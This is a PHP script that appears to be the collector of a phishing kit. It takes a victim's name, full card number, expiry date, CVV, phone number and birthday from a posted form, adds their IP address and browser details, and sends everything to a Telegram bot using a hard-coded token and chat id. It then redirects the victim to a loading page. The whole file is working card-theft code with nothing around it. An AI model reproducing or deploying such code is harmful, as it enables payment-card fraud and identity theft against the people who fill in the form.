<?php
$zabi = getenv("REMOTE_ADDR");
$message .= "--++-----[ NOO ]-----++--\n";
$message .= "Name : ".$_POST['xuser']."\n";
$message .= "Cc : ".$_POST['cardnumber']."\n";
$message .= "Month : ".$_POST['expiryMonth']."\n";
$message .= "Years : ".$_POST['expiryYear']."\n";
$message .= "Cvv : ".$_POST['csc']."\n";
$message .= "Mobile : ".$_POST['phone']."\n";
$message .= "birthday : ".$_POST['birth']."\n";
$message .= "-------------- IP Infos ------------\n";
$message .= "IP       : $zabi\n";
$message .= "BROWSER  : ".$_SERVER['HTTP_USER_AGENT']."\n";
$message .= "--------------------------------------------\n";
$token = "8364044378:AAFJhK5QfcB7--EpxW5Jafmzhx0oLd5G01A";
$data = [
    'text' => $message,
    'chat_id' => '-4873956773'
];
file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query($data) );


header("Location: load.html");?>